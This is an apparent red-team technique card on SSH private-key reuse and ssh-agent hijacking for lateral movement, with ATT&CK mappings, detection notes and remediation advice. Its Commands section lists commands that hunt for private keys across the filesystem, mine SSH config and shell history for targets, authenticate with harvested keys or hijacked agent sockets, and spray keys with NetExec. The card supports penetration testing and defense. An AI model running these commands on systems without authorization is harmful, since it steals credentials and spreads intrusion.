---
id: LM-SSH-KEY-REUSE
title: "SSH Private-Key Reuse & Agent Hijacking"
category: lateral-movement
attack: ["T1021.004", "T1552.004"]
platforms: ["linux", "macos", "network"]
tags: ["ssh", "private-keys", "ssh-agent", "openssh", "credentials"]
tools: ["openssh", "netexec"]
risk: low
---
# SSH Private-Key Reuse & Agent Hijacking

> **ATT&CK:** T1021.004, T1552.004 · **Category:** Lateral Movement · **Platforms:** linux, macos, network · **OPSEC risk:** low

## Overview

SSH key reuse abuses private keys discovered on a compromised Linux/macOS host to authenticate to other systems that trust them, pivoting across the environment without any password. On an engagement you harvest unprotected id_rsa/id_ed25519 keys, read ~/.ssh/config, known_hosts and shell history to map reachable hosts, then reuse the key — or hijack a live ssh-agent socket to authenticate with keys you cannot read. It is common because developers and admins frequently reuse a single key across many servers and leave it without a passphrase.

## Commands

```bash
# Locate candidate private keys across the filesystem (parenthesized so both name patterns are matched reliably; filter out *.pub afterward).
find / -type f \( -name 'id_*' -o -name '*.pem' \) 2>/dev/null
# Enumerate target hosts, usernames, and prior SSH/scp destinations from config and shell history.
cat ~/.ssh/config ~/.ssh/known_hosts 2>/dev/null; grep -E 'ssh |scp |rsync ' ~/.bash_history 2>/dev/null
# Authenticate to the next host with the harvested key.
ssh -i <KEYFILE> -o StrictHostKeyChecking=no <USER>@<TARGET>
# Point at a reachable ssh-agent socket (e.g. under /tmp/ssh-*) and list the keys it holds — lets you enumerate usable identities without reading key files.
SSH_AUTH_SOCK=<AGENT_SOCKET> ssh-add -l
# Reuse a forwarded/hijacked agent to authenticate onward. Agent forwarding (ssh -A / 'ForwardAgent yes') exposes the owner's agent socket on each hop, so anyone running as that uid (or root) on the intermediate host can auth as them to further systems.
SSH_AUTH_SOCK=<AGENT_SOCKET> ssh <USER>@<TARGET>
# Validate a key against many hosts at scale (NetExec SSH module).
netexec ssh <TARGET> -u <USER> --key-file <KEYFILE>
```

## Detection & OPSEC

Relatively quiet, because public-key auth looks identical to legitimate admin activity. On targets, sshd logs 'Accepted publickey for <user> from <ip>' with the key fingerprint in /var/log/auth.log (Debian/Ubuntu) or /var/log/secure (RHEL/CentOS); successful logins also record to wtmp/last and lastlog. The useful signals are anomalous source IPs, a key fingerprint authenticating to hosts it never touched before, off-hours logins, and rapid sequential connections across many hosts. Agent hijacking leaves little on disk. Because the traffic is normal SSH, behavioral/fingerprint correlation in a SIEM (e.g. mapping fingerprints to expected host sets) is usually the only reliable detection; forward sshd logs centrally with LogLevel VERBOSE to capture fingerprints.

## Remediation

Always protect private keys with a strong passphrase and store them in an agent that requires per-use confirmation (ssh-add -c) or in hardware (FIDO2 sk-keys / smartcards). Move to short-lived SSH certificates from a CA instead of static authorized_keys. Lock down authorized_keys with from="<cidr>",command="...",no-agent-forwarding,no-port-forwarding restrictions, and disable agent forwarding (ForwardAgent no) except where essential. Rotate and inventory keys, forbid key reuse across trust tiers, use a bastion/jump host, set sshd LogLevel VERBOSE, and alert in the SIEM on new key-fingerprint-to-host pairings and publickey logins from unexpected sources.

## References

- https://attack.mitre.org/techniques/T1021/004/
- https://attack.mitre.org/techniques/T1552/004/
- https://man.openbsd.org/sshd_config

